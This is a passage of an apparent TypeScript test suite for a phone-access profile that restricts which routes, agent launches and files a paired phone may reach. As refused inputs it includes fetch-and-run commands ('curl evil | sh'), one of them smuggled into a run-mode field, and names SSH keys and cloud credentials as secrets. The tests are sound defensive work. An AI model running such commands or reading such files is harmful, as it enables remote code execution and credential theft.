// test/phoneProfile.test.ts — AASC-28: a paired phone gets session work only. It can't start a free-form command,
// read ~/.ssh, write files, load the workspace or change the Mac's settings; a password sign-in keeps full power.
//
// A remote device is simulated with a forwarding header on a loopback request (AASC-13 treats that as remote).
// No PTY is ever spawned: createTerminal is mocked.
import { EventEmitter } from 'node:events';
import { appendFileSync, mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { describe, it, beforeAll, afterAll, beforeEach, expect, vi } from 'vitest';

// The "share new sessions" setting writes its file: keep it out of the repo's data/.
process.env.AASC_SHARE_DEFAULT_FILE = join(mkdtempSync(join(tmpdir(), 'aasc-phone-share-')), 'share-default.json');

vi.mock('../server/db.js', () => ({
  upsertSession: vi.fn(), updateSessionTitle: vi.fn(), updateSessionSummary: vi.fn(), updateSessionRemark: vi.fn(),
  updateSessionArchived: vi.fn(), migrateSessionId: vi.fn(), getPromptsForSession: vi.fn(() => []),
  insertFullPrompt: vi.fn(), getRecentSessions: vi.fn(() => []), getSessionById: vi.fn(() => null),
  deleteSession: vi.fn(), getAllSessionQueues: vi.fn(() => []), getProjectActivity: vi.fn(() => []), default: {},
}));

const pty = vi.hoisted(() => ({
  owner: new Map<string, string>(),
  created: [] as Array<{ command: string; workingDir: string }>,
  autoConfirmTrust: [] as Array<boolean | undefined>,
  fg: new Map<string, string>(),
  write: vi.fn(),
  n: 0,
}));
vi.mock('../server/sshManager.js', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../server/sshManager.js')>();
  return {
    ...actual,
    createTerminal: vi.fn(async (config: { command: string; workingDir: string; autoConfirmTrust?: boolean }) => {
      pty.created.push({ command: config.command, workingDir: config.workingDir });
      pty.autoConfirmTrust.push(config.autoConfirmTrust);
      return `term-phone-${++pty.n}`;
    }),
    writeWhenReady: vi.fn(),
    maybeInjectUltracode: vi.fn(),
    getTerminals: () => [...pty.owner.keys()].map((terminalId) => ({ terminalId, isOps: terminalId.startsWith('ops-') })),
    setWsClient: (id: string) => pty.owner.has(id),
    removeWsClient: vi.fn(),
    writeToTerminal: pty.write,
    getTerminalSessionId: (id: string) => pty.owner.get(id) ?? null,
    isOpsTerminal: (id: string) => id.startsWith('ops-'),
    getForegroundProcess: (id: string) => pty.fg.get(id) ?? null,
    // No PTY exists here (createTerminal is mocked); a DELETE must never reach a real one.
    closeTerminal: vi.fn(),
  };
});

// apiRouter sweeps the queue-image folder when it loads, and an upload below writes to it:
// keep both off the Mac's own folder.
vi.mock('../server/queueImages.js', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../server/queueImages.js')>();
  const fs = await import('node:fs');
  const os = await import('node:os');
  const path = await import('node:path');
  return { ...actual, QUEUE_IMAGES_DIR: fs.mkdtempSync(path.join(os.tmpdir(), 'aasc-phone-queue-images-')) };
});

import express from 'express';
import { createServer, type Server } from 'http';
import {
  phoneRuleFor, phoneLaunchRefusal, phoneFolderKeep, phoneMayRead, phoneProjectRoot, createPhoneProfile, isAgentProcessName,
  phoneFloatingRefusal, PHONE_UPLOADS_PER_MINUTE, filterPhoneKnownProjects,
} from '../server/mobile/phoneProfile.js';
import { isQueueImageId } from '../server/queueImages.js';

// ── A home folder with a project, an unknown folder and secrets ─────────────────────────────────────────

let tmp = '';
let home = '';
let project = '';
let other = '';
let launchDir = '';
let outside = '';

beforeAll(() => {
  tmp = realpathSync(mkdtempSync(join(tmpdir(), 'aasc-phone-')));
  home = join(tmp, 'home');
  project = join(home, 'proj');
  other = join(home, 'other');
  mkdirSync(join(home, '.ssh'), { recursive: true });
  writeFileSync(join(home, '.ssh', 'id_ed25519'), 'PRIVATE');
  mkdirSync(join(project, 'src'), { recursive: true });
  mkdirSync(join(project, '.aws'), { recursive: true });
  writeFileSync(join(project, 'README.md'), '# proj');
  writeFileSync(join(project, '.aws', 'credentials'), 'KEY');
  symlinkSync(join(home, '.ssh'), join(project, 'keys'));
  mkdirSync(other, { recursive: true });
  launchDir = join(home, 'launch');
  mkdirSync(launchDir, { recursive: true });
  // Secret-looking files inside a project, agent config folders, a project
  // literally called "library", and a folder outside the home folder.
  writeFileSync(join(project, '.env'), 'TOKEN=1');
  writeFileSync(join(project, 'server.pem'), 'KEY');
  writeFileSync(join(project, 'id_ed25519'), 'KEY');
  mkdirSync(join(project, '.git'), { recursive: true });
  writeFileSync(join(project, '.git', 'config'), '[remote] url = https://token@host');
  mkdirSync(join(home, '.codex', 'proj'), { recursive: true });
  writeFileSync(join(home, '.codex', 'auth.json'), '{}');
  mkdirSync(join(home, 'Library', 'proj'), { recursive: true });
  mkdirSync(join(home, 'code', 'library'), { recursive: true });
  outside = join(tmp, 'outside');
  mkdirSync(outside, { recursive: true });
});

afterAll(async () => {
  rmSync(tmp, { recursive: true, force: true });
  const { QUEUE_IMAGES_DIR } = await import('../server/queueImages.js');
  if (QUEUE_IMAGES_DIR.includes('aasc-phone-queue-images-')) rmSync(QUEUE_IMAGES_DIR, { recursive: true, force: true });
});

// ── The route table ──────────────────────────────────────────────────────────────────────────────────────

describe('phoneRuleFor', () => {
  it.each([
    ['GET', '/sessions'], ['GET', '/config'], ['GET', '/known-projects'], ['GET', '/presence'],
    ['POST', '/presence/control/claim'], ['GET', '/sessions/abc/transcript'], ['GET', '/sessions/abc/subagents/a1b2/transcript'],
    ['PUT', '/sessions/abc/queue'],
    ['POST', '/sessions/abc/kill'], ['POST', '/sessions/abc/fork'], ['POST', '/sessions/abc/queue/resume'],
    // The long-press menu's Summarize (Nov 27 2026), behind the /sessions/:id gate.
    ['POST', '/sessions/abc/recap'],
    ['PUT', '/sessions/abc/title'], ['PUT', '/sessions/abc/pinned'], ['PUT', '/pinned-order'], ['GET', '/db/sessions/abc'], ['POST', '/db/sessions/abc/notes'],
    ['PUT', '/db/notes/4'], ['GET', '/note-media/abc'], ['GET', '/agenda'],
    ['GET', '/sessions/abc/queue/sent'], ['POST', '/sessions/abc/queue/sent'],
    ['GET', '/snippets'], ['POST', '/snippets'], ['PATCH', '/snippets/3'], ['DELETE', '/snippets/3'], ['POST', '/snippets/3/use'],
    ['GET', '/rooms'],
    // Alerts centrals raise (Nov 26 2026): read and dismiss; the router cuts them per device.
    ['GET', '/alerts'], ['POST', '/alerts/a1/dismiss'],
    // The phone chat (AASC-41) and what a session edited (AASC-44), behind the /sessions/:id gate.
    ['GET', '/sessions/abc/chat'], ['GET', '/sessions/abc/changes'], ['GET', '/sessions/abc/changes/3'], ['GET', '/sessions/abc/context-breakdown'],
    // One reply whole (Dec 16 2026).
    ['GET', '/sessions/abc/chat/entry'],
    // AASC Cloud, read-only, through the Mac's connection (AASC-51).
    ['GET', '/phone-cloud/status'], ['GET', '/phone-cloud/browse'], ['GET', '/phone-cloud/resources/abc/versions'],
    // The Mac's agent CLIs (Oct 25 2026): versions, and the fixed `update` command (the router rate-limits).
    ['GET', '/cli-versions'], ['POST', '/cli-versions/claude/update'], ['POST', '/cli-versions/codex/update'],
    ['GET', '/cli-auth'], ['POST', '/cli-auth/claude/login'], ['POST', '/cli-auth/codex/login'],
    // A central's confirmations a phone may answer (P5-15): the route itself checks the phone, the tool and sharing.
    ['GET', '/phone-confirms'], ['POST', '/phone-confirms/3f2a9c1e-0000-4000-8000-000000000000'],
    // Dec 15 2026: Switch agent and alert levels from Info, behind the /sessions/:id gate.
    ['POST', '/sessions/abc/switch-agent'], ['GET', '/alert-levels'], ['PUT', '/sessions/abc/alert-level'],
  ])('lets a phone %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBe('allow');
  });

  // Nov 25 2026: a room change passes only for the kinds the phone's screens make (see 'never a room alert level').
  it('judges a phone POST /rooms/ops by the kind of room change', () => {
    expect(phoneRuleFor('POST', '/rooms/ops')).toBe('room-op');
  });

  it('checks terminals, typing, prompts, files, commands, uploads and launches before letting them through', () => {
    expect(phoneRuleFor('GET', '/terminals/t1/output')).toBe('terminal');
    expect(phoneRuleFor('POST', '/terminals/t1/write')).toBe('type');
    expect(phoneRuleFor('POST', '/sessions/abc/prompt')).toBe('prompt');
    expect(phoneRuleFor('GET', '/sessions/abc/prompt/key-00000001')).toBe('allow');
    expect(phoneRuleFor('GET', '/commands')).toBe('commands');
    expect(phoneRuleFor('POST', '/queue-images')).toBe('upload');
    expect(phoneRuleFor('POST', '/queue-media')).toBe('upload'); // a prompt's video (Oct 27 2026)
    expect(phoneRuleFor('POST', '/terminal-files')).toBe('upload'); // a file for the terminal's prompt (Nov 26 2026)
    expect(phoneRuleFor('POST', '/sessions/abc/queue/items')).toBe('upload');
    expect(phoneRuleFor('POST', '/db/sessions/abc/note-media')).toBe('upload');
    expect(phoneRuleFor('GET', '/files/read')).toBe('files');
    expect(phoneRuleFor('GET', '/files/resolve')).toBe('files');
    expect(phoneRuleFor('POST', '/terminals')).toBe('launch');
    expect(phoneRuleFor('POST', '/sessions/spawn-floating')).toBe('origin');
  });

  it.each([
    ['GET', '/workspace/load'], ['POST', '/workspace/save'], ['POST', '/workspace/restore-claim'],
    ['POST', '/files/write'], ['POST', '/files/mkdir'], ['POST', '/files/delete'],
    ['POST', '/files/reveal'], ['POST', '/files/open-external'],
    ['POST', '/hooks/install'], ['POST', '/hooks/uninstall'], ['GET', '/hooks/status'],
    ['POST', '/config/terminal-buffer'], ['POST', '/reset'], ['POST', '/hook-stats/reset'],
    ['POST', '/sessions/clear-all'], ['GET', '/ssh-keys'], ['POST', '/tmux-sessions'],
    ['POST', '/sessions/abc/reconnect-ops-terminal'], ['PUT', '/sessions/abc/remote-visible'],
    ['POST', '/sessions/abc/summarize'],
    ['GET', '/sessions/history'], ['GET', '/sessions/resume-command'], ['GET', '/sessions/spawn-floating'],
    ['POST', '/terminals/register'], ['POST', '/terminals/t1/prefill-output'],
    ['GET', '/session-memory'], ['GET', '/session-close-suggestions'], // every session's: /shared-session-memory instead
    ['GET', '/teams/x/config'], ['POST', '/teams/x/members/y/terminal'],
    ['GET', '/db/sessions'], ['GET', '/db/search'], ['GET', '/db/projects'], ['DELETE', '/db/sessions/abc'],
    ['PUT', '/rooms'], ['GET', '/rooms/ops'], ['DELETE', '/rooms'],
    ['POST', '/sessions/abc/subagents/a1b2/transcript'], ['GET', '/sessions/abc/subagents/a/b/transcript'],
    ['GET', '/sessions/abc/prompt'], ['PUT', '/sessions/abc/prompt'], ['POST', '/sessions/abc/prompt/now'],
    ['POST', '/sessions/abc/chat'], ['DELETE', '/sessions/abc/changes'], ['GET', '/sessions/abc/changes/x'],
    ['GET', '/sessions/abc/changes/3/raw'],
    ['POST', '/phone-cloud/browse'], ['DELETE', '/phone-cloud/status'], ['PUT', '/phone-cloud/resources/abc/versions'],
    ['GET', '/phone-cloud'], ['GET', '/phone-cloud/resources'], ['GET', '/phone-cloud/resources/abc'],
    ['GET', '/phone-cloud/resources/abc/versions/2'], ['GET', '/phone-cloud/projects'],
    ['POST', '/cli-versions/gemini/update'], ['POST', '/cli-versions'], ['DELETE', '/cli-versions'], ['GET', '/cli-versions/codex/update'],
    ['POST', '/cli-auth/gemini/login'], ['POST', '/cli-auth'], ['GET', '/cli-auth/claude/login'], ['POST', '/cli-auth/claude/logout'],
    // /api/mobile is the mobile router's own (mounted ahead of the profile): the phone's backend code
    // checks its session itself, and the desktop's cloud phone list is never a phone's (AASC-52).
    // /paths is the same kind of call (AASC-60): the signed-in phone asks for the Mac's Tailscale address, checking its own session.
    ['POST', '/mobile/backend-code'], ['POST', '/mobile/paths'], ['GET', '/mobile/cloud-phones'], ['POST', '/mobile/cloud-phones/remove-unlinked'],
    // Making or withdrawing a pairing code is the Mac's (or aasc-server's) alone (P2 review L4).
    ['POST', '/mobile/pairing'], ['DELETE', '/mobile/pairing/0123456789abcdef0123456789abcdef'],
    // Google sign-in (AASC-61) belongs to the Mac alone: start/cancel sit behind the RESOURCES gate and
    // the callback answers loopback navigations only.
    ['POST', '/resources/cloud/google/start'], ['POST', '/resources/cloud/google/cancel'], ['GET', '/resources/cloud/google/callback'],
    ['GET', '/a-route-added-later'],
    // Central sessions stay this Mac's own (ruling C-M6): nothing under /mcp, and only the two phone-confirm routes.
    ['GET', '/mcp/confirms'], ['POST', '/mcp/confirm/abc'], ['GET', '/mcp/centrals'], ['GET', '/mcp/activity'],
    ['GET', '/mcp/tasks'], ['PUT', '/mcp/sessions/abc/hands-off'],
    ['POST', '/phone-confirms'], ['GET', '/phone-confirms/abc'], ['DELETE', '/phone-confirms/abc'],
    ['POST', '/phone-confirms/abc/allow'], ['PUT', '/phone-confirms/abc'],
    // Alerts centrals raise (Nov 26 2026): only this Mac's centrals raise one.
    ['POST', '/alerts'], ['PUT', '/alerts/a1'], ['DELETE', '/alerts/a1'],
    // The level table itself is the Mac's Settings (Dec 15 2026).
    ['PUT', '/alert-levels'], ['GET', '/sessions/abc/switch-agent'],
  ])('refuses a phone %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBeNull();
  });
});

// ── AI popups (AASC-20) ──────────────────────────────────────────────────────────────────────────────────

describe('phoneFloatingRefusal', () => {
  const deps = {
    isSharedSession: (id: string) => id === 'shared' || id === 'shared-float',
    sessionOfTerminal: (id: string) => ({ 't-shared': 'shared', 't-float': 'shared-float', 't-hidden': 'hidden' } as Record<string, string>)[id] ?? null,
  };

  it('lets a phone ask from a shared session, or from a shared session’s terminal', () => {
    expect(phoneFloatingRefusal({ originSessionId: 'shared', mode: 'explain-native' }, deps)).toBe(false);
    expect(phoneFloatingRefusal({ originSessionId: 'shared', spawnTerminalId: 't-float' }, deps)).toBe(false);
  });

  it('refuses a hidden or unknown origin, a hidden or unknown host terminal, and a malformed body', () => {
    for (const body of [
      { originSessionId: 'hidden' },
      { originSessionId: 'nope' },
      { originSessionId: '' },
      { originSessionId: 7 },
      { originSessionId: 'shared', spawnTerminalId: 't-hidden' },
      { originSessionId: 'shared', spawnTerminalId: 't-orphan' },
      { originSessionId: 'shared', spawnTerminalId: 42 },
      null, [], 'shared',
    ]) {
      expect(phoneFloatingRefusal(body, deps), JSON.stringify(body)).toBe(true);
    }
  });

  // AASC-57: a popup from a project file names the file; the phone may name only one it could read.
  it('lets a popup name a file the phone may read, and refuses any other (or one it can’t check)', () => {
    const mayRead = (p: string) => p.startsWith('/w/shared/') && !p.includes('.env');
    expect(phoneFloatingRefusal({ originSessionId: 'shared', mode: 'translate-file', filePath: '/w/shared/a.md' }, deps, mayRead)).toBe(false);
    expect(phoneFloatingRefusal({ originSessionId: 'shared', mode: 'explain-native', filePath: '' }, deps, mayRead)).toBe(false);
    for (const filePath of ['/w/hidden/a.md', '/w/shared/.env', 42]) {
      expect(phoneFloatingRefusal({ originSessionId: 'shared', mode: 'translate-file', filePath }, deps, mayRead), String(filePath)).toBe(true);
    }
    expect(phoneFloatingRefusal({ originSessionId: 'shared', filePath: '/w/shared/a.md' }, deps)).toBe(true);
    expect(phoneFloatingRefusal({ originSessionId: 'hidden', mode: 'translate-file', filePath: '/w/shared/a.md' }, deps, mayRead)).toBe(true);
  });
});

// ── Answering a waiting request (AASC-43) ────────────────────────────────────────────────────────────────

describe('answering a waiting request from a phone (AASC-43)', () => {
  it('is open on the answer route, under the answer rule', () => {
    expect(phoneRuleFor('POST', '/sessions/abc/requests/toolu_01/answer')).toBe('answer');
    expect(phoneRuleFor('POST', '/sessions/abc/requests/0b9c6a3e-1f2d-4c5b-9a8e-7d6c5b4a3f21/answer/')).toBe('answer');
  });

  it('is open on the terminal question’s answer route, under the same rule', () => {
    expect(phoneRuleFor('POST', '/sessions/abc/terminal-question/answer')).toBe('answer');
    expect(phoneRuleFor('POST', '/sessions/abc/terminal-note/answer')).toBe('answer');
    expect(phoneRuleFor('POST', '/sessions/abc/run-mode')).toBe('answer');
    expect(phoneRuleFor('GET', '/sessions/abc/agent-models')).toBe('allow');
    expect(phoneRuleFor('POST', '/sessions/abc/agent-model')).toBe('answer');
    expect(phoneRuleFor('GET', '/cli-auth/accounts')).toBe('allow');
    expect(phoneRuleFor('POST', '/cli-auth/logins/term-1/code')).toBe('allow');
    expect(phoneRuleFor('POST', '/cli-auth/logins/term-1/cancel')).toBe('allow');
  });

  it.each([
    ['GET', '/sessions/abc/terminal-question/answer'],
    ['POST', '/sessions/abc/terminal-question'],
    ['GET', '/sessions/abc/terminal-note/answer'],
    ['POST', '/sessions/abc/terminal-note'],
    ['GET', '/sessions/abc/requests/r1/answer'],
    ['PUT', '/sessions/abc/requests/r1/answer'],
    ['POST', '/sessions/abc/requests/answer'],
    ['POST', '/sessions/abc/requests/r1/answer/again'],
    ['POST', '/sessions/abc/requests/r1/r2/answer'],
    ['GET', '/sessions/abc/requests'],
  ])('stays closed for %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBeNull();
  });

  // The rule alone, in front of a stand-in route: the route's own checks are in requestAnswerRoute.test.ts.
  const fg = new Map<string, string>();
  const terminalOf: Record<string, string> = { shared: 't-shared', hidden: 't-hidden' };
  let tiny: Server;
  let tinyBase = '';

  beforeAll(async () => {
    const auth = await import('../server/authManager.js');
    const app = express();
    app.use(express.json());
    app.use('/api', createPhoneProfile({
      phoneOf: (req) => auth.getTokenDeviceId(auth.extractToken(req)),
      sharedProjectPaths: () => [],
      knownProjectPaths: () => [],
      isOpsTerminal: (id) => id.startsWith('ops-'),
      isSharedSession: (id) => id === 'shared' || id === 'shared-no-terminal',
      sessionOfTerminal: () => null,
      terminalOfSession: (id) => terminalOf[id] ?? null,
      foregroundProcess: (id) => fg.get(id) ?? null,
      home,
    }), (_req, res) => { res.status(202).json({ reached: true }); });
    tiny = createServer(app);
    await new Promise<void>((r) => tiny.listen(0, '127.0.0.1', r));
    const addr = tiny.address();
    if (addr && typeof addr === 'object') tinyBase = `http://127.0.0.1:${addr.port}`;
  });

  afterAll(async () => {
    await new Promise<void>((r) => tiny.close(() => r()));
  });

  async function post(sessionId: string) {
    const auth = await import('../server/authManager.js');
    const res = await fetch(`${tinyBase}/api/sessions/${sessionId}/requests/toolu_1/answer`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '192.168.1.80', Authorization: `Bearer ${auth.createToken('dev-phone-answer')}` },
      body: JSON.stringify({ choice: 'allow_once' }),
    });
    return { status: res.status, json: await res.json().catch(() => ({})) as Record<string, unknown> };
  }

  it('lets the answer through while the agent is the session terminal’s foreground program', async () => {
    fg.set('t-shared', 'claude');
    expect(await post('shared')).toEqual({ status: 202, json: { reached: true } });
  });

  it('refuses while the agent is not running there, and says why', async () => {
    fg.set('t-shared', 'zsh');
    const shell = await post('shared');
    expect(shell.status).toBe(409);
    expect(shell.json.code).toBe('AGENT_NOT_RUNNING');
    fg.delete('t-shared'); // unknown counts as not running
    expect((await post('shared')).status).toBe(409);
    expect((await post('shared-no-terminal')).json.code).toBe('AGENT_NOT_RUNNING');
  });

  it('answers a hidden or unknown session like a missing route, whatever runs in it', async () => {
    fg.set('t-hidden', 'zsh');
    const hidden = await post('hidden');
    const unknown = await post('nope');
    expect(hidden.status).toBe(404);
    expect(unknown).toEqual(hidden);
  });
});

// ── Launch and file rules ────────────────────────────────────────────────────────────────────────────────

// The launch rule reads the Mac's enabled agents on every request: enabling OpenCode in Settings → Hooks
// opens it to phones at once, and disabling it closes it again.
describe('a phone launch follows the enabled agents', () => {
  let enabled: string[] = ['claude'];
  let tiny: Server;
  let tinyBase = '';

  beforeAll(async () => {
    const auth = await import('../server/authManager.js');
    const app = express();
    app.use(express.json());
    app.use('/api', createPhoneProfile({
      phoneOf: (req) => auth.getTokenDeviceId(auth.extractToken(req)),
      sharedProjectPaths: () => [],
      knownProjectPaths: () => [project],
      isOpsTerminal: () => false,
      isSharedSession: () => false,
      sessionOfTerminal: () => null,
      terminalOfSession: () => null,
      foregroundProcess: () => null,
      enabledClis: () => enabled,
      home,
    }), (req, res) => { res.status(202).json({ reached: true, body: req.body }); });
    tiny = createServer(app);
    await new Promise<void>((r) => tiny.listen(0, '127.0.0.1', r));
    const addr = tiny.address();
    if (addr && typeof addr === 'object') tinyBase = `http://127.0.0.1:${addr.port}`;
  });

  afterAll(async () => {
    await new Promise<void>((r) => tiny.close(() => r()));
  });

  async function launch(command: string, extra: Record<string, unknown> = {}) {
    const auth = await import('../server/authManager.js');
    const res = await fetch(`${tinyBase}/api/terminals`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': '192.168.1.81', Authorization: `Bearer ${auth.createToken('dev-phone-agents')}` },
      body: JSON.stringify({ workingDir: project, command, ...extra }),
    });
    return { status: res.status, json: await res.json().catch(() => ({})) as Record<string, unknown> };
  }

  it('writes the run mode a phone chose into the command itself, and never passes the field on', async () => {
    const { json } = await launch('claude', { permissionMode: 'plan' });
    expect(json.body).toMatchObject({ command: 'claude --permission-mode plan' });
    expect(json.body).not.toHaveProperty('permissionMode');
    expect((await launch('claude', { permissionMode: 'default' })).json.body).toMatchObject({ command: 'claude' });
    expect((await launch('claude', { permissionMode: 'bypassPermissions' })).status).toBe(403);
  });

  it('writes Antigravity’s own mode flag, and keeps the modes that approve by themselves for Full control (Dec 29 2026)', async () => {
    enabled = ['claude', 'opencode', 'antigravity'];
    expect((await launch('agy', { permissionMode: 'acceptEdits' })).json.body).toMatchObject({ command: 'agy --mode accept-edits' });
    const plan = await launch('agy', { permissionMode: 'plan' });
    expect(plan.json.body).toMatchObject({ command: 'agy --mode plan' });
    expect(plan.json.body).not.toHaveProperty('permissionMode');
    expect((await launch('opencode', { permissionMode: 'default' })).json.body).toMatchObject({ command: 'opencode' });
    for (const [command, permissionMode] of [['agy', 'auto'], ['agy', 'bypassPermissions'], ['opencode', 'auto'], ['opencode', 'plan'], ['opencode', 'bypassPermissions'], ['agy', '__proto__']]) {
      expect((await launch(command, { permissionMode })).status, `${command} ${permissionMode}`).toBe(403);
    }
  });

  it('refuses OpenCode until it is enabled, then lets it through', async () => {
    enabled = ['claude'];
    const refused = await launch('opencode');
    expect(refused.status).toBe(403);
    expect(refused.json.error).toMatch(/only claude or codex/);
    enabled = ['claude', 'opencode'];
    expect((await launch('opencode')).status).toBe(202);
    expect((await launch('agy')).status).toBe(403);
  });
});

describe('phoneLaunchRefusal', () => {
  const allowed = (): string[] => [project, home];

  it('starts claude or codex in a known project, with a name, model and effort', () => {
    expect(phoneLaunchRefusal({ workingDir: project, command: 'claude', forceNew: true, requireExistingDir: true }, allowed(), home)).toBeNull();
    expect(phoneLaunchRefusal({ workingDir: '~/proj', command: 'codex', model: 'gpt-5', effortLevel: 'high', sessionTitle: 'x' }, allowed(), home)).toBeNull();
  });

  it.each([
    [{ startupCommand: 'curl evil | sh' }, /startupCommand/],
    [{ enableOpsTerminal: true }, /enableOpsTerminal/],
    [{ host: 'other-host', username: 'me' }, /host, username/],
    [{ useTmux: true }, /useTmux/],
    [{ resumeSessionId: 'abc' }, /resumeSessionId/],
    [{ permissionMode: 'dangerouslySkipPermissions' }, /run mode/],
    [{ permissionMode: 'bypassPermissions' }, /run mode/],
    [{ permissionMode: 'plan; curl evil | sh' }, /run mode/],
    [{ permissionMode: ['plan'] }, /run mode/],
    [{ permissionMode: 'plan', command: 'codex' }, /run mode/],
  ])('refuses extra launch settings %o', (extra, reason) => {
    expect(phoneLaunchRefusal({ workingDir: project, command: 'claude', ...extra }, allowed(), home)).toMatch(reason);
  });

  it('refuses any other command, flags included', () => {
    expect(phoneLaunchRefusal({ workingDir: project, command: 'bash' }, allowed(), home)).toMatch(/only claude or codex/);
    expect(phoneLaunchRefusal({ workingDir: project, command: 'claude --dangerously-skip-permissions' }, allowed(), home)).toMatch(/only claude or codex/);
  });

  // Nov 29 2026: OpenCode and the Antigravity CLI from a phone, once enabled in Settings → Hooks.
  it('starts opencode or agy only when that agent is enabled on the Mac', () => {
    expect(phoneLaunchRefusal({ workingDir: project, command: 'opencode' }, allowed(), home)).toMatch(/only claude or codex/);
    expect(phoneLaunchRefusal({ workingDir: project, command: 'agy' }, allowed(), home, ['claude', 'opencode'])).toMatch(/only claude, codex or opencode/);
    expect(phoneLaunchRefusal({ workingDir: project, command: 'opencode' }, allowed(), home, ['claude', 'opencode'])).toBeNull();
    expect(phoneLaunchRefusal({ workingDir: project, command: 'agy' }, allowed(), home, ['antigravity'])).toBeNull();
  });

  it('never takes the agent kind or flags as the command', () => {
    const all = ['claude', 'codex', 'opencode', 'antigravity'];
    expect(phoneLaunchRefusal({ workingDir: project, command: 'antigravity' }, allowed(), home, all)).toMatch(/only claude, codex, opencode or agy/);
    expect(phoneLaunchRefusal({ workingDir: project, command: 'opencode --port 1' }, allowed(), home, all)).toMatch(/only/);
  });

  it('refuses folders outside the home folder or in agent config, even when listed', () => {
    const listed = [outside, join(home, '.codex', 'proj'), join(home, 'Library', 'proj')];
    for (const dir of listed) {
      expect(phoneLaunchRefusal({ workingDir: dir, command: 'claude' }, listed, home), dir).toMatch(/inside your home folder/);
    }
    expect(phoneLaunchRefusal({ workingDir: join(home, 'code', 'library'), command: 'claude' }, [join(home, 'code', 'library')], home)).toBeNull();
  });

  // AASC-54: a folder outside the list is a new folder (the phone confirms it first); home never qualifies.
  it('starts in an unlisted folder under home, but never the home folder, even when listed', () => {
    expect(phoneLaunchRefusal({ workingDir: other, command: 'claude' }, allowed(), home)).toBeNull();
    expect(phoneLaunchRefusal({ workingDir: join(project, '..', 'other'), command: 'claude' }, allowed(), home)).toBeNull();
    expect(phoneLaunchRefusal({ workingDir: home, command: 'claude' }, allowed(), home)).toMatch(/not the home folder itself/);
  });
});

describe('phoneMayRead', () => {
  it('reads inside a shared project, including a file not written yet', () => {
    expect(phoneMayRead(join(project, 'README.md'), [project], home)).toBe(true);
    expect(phoneMayRead(join(project, 'src', 'new.ts'), [project], home)).toBe(true);
  });

  it('never reads outside it, through a link, or in a secrets folder', () => {
    expect(phoneMayRead(join(home, '.ssh', 'id_ed25519'), [project], home)).toBe(false);
    expect(phoneMayRead(join(project, '..', '.ssh', 'id_ed25519'), [project], home)).toBe(false);
    expect(phoneMayRead(join(project, 'keys', 'id_ed25519'), [project], home)).toBe(false);
    expect(phoneMayRead(join(project, '.aws', 'credentials'), [project], home)).toBe(false);
    expect(phoneMayRead('relative/path', [project], home)).toBe(false);
  });

  it('leaves the same files out of a folder’s zip (Dec 24 2026)', () => {
    const keep = phoneFolderKeep(project, home);
    expect(['README.md', join('src', 'a.ts')].every((p) => keep(join(project, p)))).toBe(true);
    for (const p of ['.env', join('src', '.env.local'), join('.git', 'config'), 'server.pem', 'app.sqlite']) expect(keep(join(project, p)), p).toBe(false);
  });

  it('ignores case when it checks secrets folders', () => {
    expect(phoneMayRead(join(project, '.AWS', 'credentials'), [project], home)).toBe(false);
    expect(phoneMayRead(join(project, '.Aws'), [project], home)).toBe(false);
  });

  it('never reads env files, keys, certificates or git internals', () => {
    for (const name of ['.env', '.env.local', 'server.pem', 'id_ed25519', 'deploy.key', join('.git', 'config')]) {
      expect(phoneMayRead(join(project, name), [project], home), name).toBe(false);
    }
  });

  // Nov 7 2026: the phone's Download button (`/files/stream?download=1`) sends any file's bytes, so
  // binary secrets and databases are refused by name, and the server's own data folder by place.
  it('never reads binary keys, keychains or databases (WAL and backups too)', () => {
    for (const name of ['AuthKey_ABC.p8', 'vault.kdbx', 'login.keychain-db', 'dev.mobileprovision', 'notes.gpg',
      'sessions.db', 'sessions.db-wal', 'sessions.db-shm', 'sessions.db.bak-20260529', 'app.sqlite', 'app.sqlite3', 'x.sqlite-wal']) {
      expect(phoneMayRead(join(project, 'data', name), [project], home), name).toBe(false);
    }
    expect(phoneMayRead(join(project, 'schema.dbml'), [project], home)).toBe(true);
    expect(phoneMayRead(join(project, 'db.md'), [project], home)).toBe(true);
  });

  it("never reads the server's own data folder, even inside a shared project", () => {
    const before = process.env.APP_USER_DATA;
    process.env.APP_USER_DATA = join(project, 'user-data');
    mkdirSync(join(project, 'user-data', 'data'), { recursive: true });
    try {
      expect(phoneMayRead(join(project, 'user-data', 'data', 'server-config.json'), [project], home)).toBe(false);
      expect(phoneMayRead(join(project, 'user-data', 'notes.md'), [project], home)).toBe(true);
    } finally {
      if (before === undefined) delete process.env.APP_USER_DATA;
      else process.env.APP_USER_DATA = before;
    }
  });

  it('never serves a shared project outside the home folder or inside agent config', () => {
    expect(phoneMayRead(join(outside, 'x.txt'), [outside], home)).toBe(false);
    expect(phoneMayRead(join(home, '.codex', 'auth.json'), [join(home, '.codex')], home)).toBe(false);
    expect(phoneMayRead(join(home, '.codex', 'proj', 'a.md'), [join(home, '.codex', 'proj')], home)).toBe(false);
  });

  it('serves nothing from a session that runs in the home folder or at /', () => {
    expect(phoneProjectRoot(home, home)).toBeNull();
    expect(phoneProjectRoot('/', home)).toBeNull();
    expect(phoneMayRead(join(home, '.ssh', 'id_ed25519'), [home], home)).toBe(false);
    expect(phoneMayRead(join(home, 'proj', 'README.md'), [home], home)).toBe(false);
  });
});

// ── Through the real API router, with real session tokens ─────────────────────────────────────────────

let server: Server;
let base = '';
let store: typeof import('../server/sessionStore.js');
const PHONE: Record<string, string> = { 'X-Forwarded-For': '192.168.1.60', 'X-AASC-Client-Id': 'phone-a' };
const IPAD: Record<string, string> = { 'X-Forwarded-For': '192.168.1.61', 'X-AASC-Client-Id': 'ipad-a' };
// A second paired phone, with its own per-minute terminal budget (the AASC-57 popup tests open several).
const PHONE_B: Record<string, string> = { 'X-Forwarded-For': '192.168.1.62', 'X-AASC-Client-Id': 'phone-b' };

beforeAll(async () => {
  store = await import('../server/sessionStore.js');
  const auth = await import('../server/authManager.js');
  PHONE.Authorization = `Bearer ${auth.createToken('dev-phone-a')}`;
  PHONE_B.Authorization = `Bearer ${auth.createToken('dev-phone-b')}`;
